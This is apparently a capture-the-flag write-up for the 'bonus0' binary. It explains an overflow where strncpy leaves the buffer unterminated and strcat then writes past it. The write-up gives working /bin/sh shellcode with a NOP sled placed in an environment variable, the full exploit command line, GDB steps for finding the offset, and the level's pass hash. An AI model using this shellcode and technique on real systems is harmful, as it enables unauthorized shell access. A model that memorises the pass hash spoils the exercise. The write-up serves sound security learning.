# Intro

This guide describes the process used to exploit a legacy stack-based buffer overflow in the `bonus0` executable. The vulnerability comes from unsafe string handling that allows input to overflow a fixed-size stack buffer and eventually overwrite control data such as the saved frame pointer and return address.

The objective is to redirect execution into shellcode placed in the process environment, which ultimately triggers `system("/bin/sh")` or an equivalent `execve("/bin/sh")` payload.

# Exploit

The `bonus0` binary contains a stack overflow caused by concatenating user-controlled strings into a fixed-size local buffer using legacy C string functions.

Because the program does not properly terminate or bound-check the buffer, it becomes possible to:

- fill the destination buffer exactly
- leave it unterminated
- force `strcat()` to scan past the intended boundary
- overwrite saved stack data
- redirect execution flow to attacker-controlled memory

---

# Type of Exploit

## Stack-Based Buffer Overflow

The vulnerability is caused by unsafe string operations on a fixed-size stack buffer.

A typical pattern is:

```c
strncpy(buffer, input, 20);
strcat(buffer, second_input);
```

If the first copy fills the buffer completely, no null terminator is guaranteed. When `strcat()` runs, it keeps scanning memory until it finds a `\0`, even if that means reading beyond the local stack buffer.

This allows the attacker to overwrite:

- saved frame pointer
- saved return address
- nearby stack metadata

---

# Step by step

## Step 0 – Place Shellcode in the Environment

The payload is first stored in an environment variable so it lives in process memory.

Example:

```bash
export PAYLOAD=$(python -c 'print "\x90"*50000 + "\x31\xc0\x50\x68\x2f\x2f\x73\x68\x68\x2f\x62\x69\x6e\x89\xe3\x50\x53\x89\xe1\xb0\x0b\xcd\x80"')
```

### Why this works

Environment variables are mapped into the process stack area when the program starts. A large NOP sled makes the shellcode easier to reach because the return address only needs to land somewhere inside the sled.

---

## Step 1 – Fill the First Buffer Exactly

The first input is crafted to fully occupy the local buffer.

Example:

```text
AAAAAAAAAAAAAAAAAAAA
```

This is 20 bytes of filler.

### Why this matters

If the buffer is filled exactly, `strncpy()` may not append a null terminator. That leaves the destination string unterminated, which is exactly what makes `strcat()` dangerous.

---

## Step 2 – Build the Second Input

The second input contains padding followed by a return address that points into the environment block.

Example layout:

```text
BBBBBBBBB + <return address>
```

### Why this works

The padding shifts the overwrite so the final 4-byte address lands on the saved return address.

That return address is chosen to point into:

```text
PAYLOAD
```

where the NOP sled and shellcode were stored.

---

## Step 3 – Understand the `strcat()` Effect

When the binary performs concatenation, it must first find the end of the first string.

If the first buffer has no `\0`, `strcat()` keeps reading memory beyond the local array until it finds one.

That behavior causes the stack layout to collapse into attacker-controlled data, eventually overwriting control-flow data such as the return address.

---

## Step 4 – Maintain Input Timing

The exploit uses two separate inputs, so timing matters.

A common approach is to feed the first string, pause briefly, then feed the second string.

Example:

```python
sys.stdout.write(input1 + "\n")
sys.stdout.flush()
time.sleep(0.5)
sys.stdout.write(input2 + "\n")
sys.stdout.flush()
```

### Why this works

The target program reads input in stages. If both values arrive too early, the program may consume them incorrectly or fail to reach the intended vulnerable path in the right order.

---

## Step 5 – Keep Standard Input Open

When the payload spawns a shell, the shell needs an open stdin stream.

Example:

```bash
(python -c '...'; cat) | ./target_binary
```

### Why this works

`cat` keeps the pipe open, so the spawned shell stays interactive instead of immediately exiting on EOF.

---

# Memory Flow

## Environment Stage

The shellcode is loaded into the environment as a large NOP sled followed by shellcode.

## Stack Stage

The first user input fills the vulnerable local buffer.

## Overflow Stage

The second input extends into saved stack data and overwrites the return address.

## Execution Stage

When the function returns, execution jumps into the NOP sled and slides into the shellcode.

---

# Payload Breakdown

| Component | Purpose |
|---|---|
| `\x90 * 50000` | Large NOP sled |
| shellcode bytes | Spawns `/bin/sh` |
| `20 bytes filler` | Fills the local buffer |
| `9 bytes padding` | Reaches the return address |
| `4-byte target address` | Redirects execution into the environment |

---

# How the Values Are Found

## Buffer Size

The local buffer size is found by inspecting the binary in GDB or by reading the disassembly.

Useful commands:

```gdb
disassemble main
disassemble vuln_function
```

Look for stack allocations and calls to `strncpy()` / `strcat()`.

---

## Return Address Offset

The overwrite offset is found by testing with repeated patterns and checking where the saved return address gets corrupted.

Useful commands:

```gdb
run
info registers
x/32wx $esp
bt
```

If EIP changes to something like `0x41414141`, the offset is confirmed.

---

## Environment Address

The shellcode address is found by examining the process environment and stack mapping.

Useful commands:

```gdb
info proc mappings
x/200x $esp
```

You can also print the environment from the shell before launching the binary:

```bash
env | grep PAYLOAD
```

---

# Final Exploit Structure

A typical execution flow looks like this:

```bash
export PAYLOAD=$(python -c 'print "\x90"*50000 + shellcode')
(python -c 'print "A"*20; print "B"*9 + target_address'; cat) | ./bonus0
```

The exact target address is chosen so the overwritten return address points into the environment buffer containing the NOP sled.

# Pass
```text
cd1f77a585965341c37a1774a1d1686326e1fc53aaa5459c840409d4d06523c9
```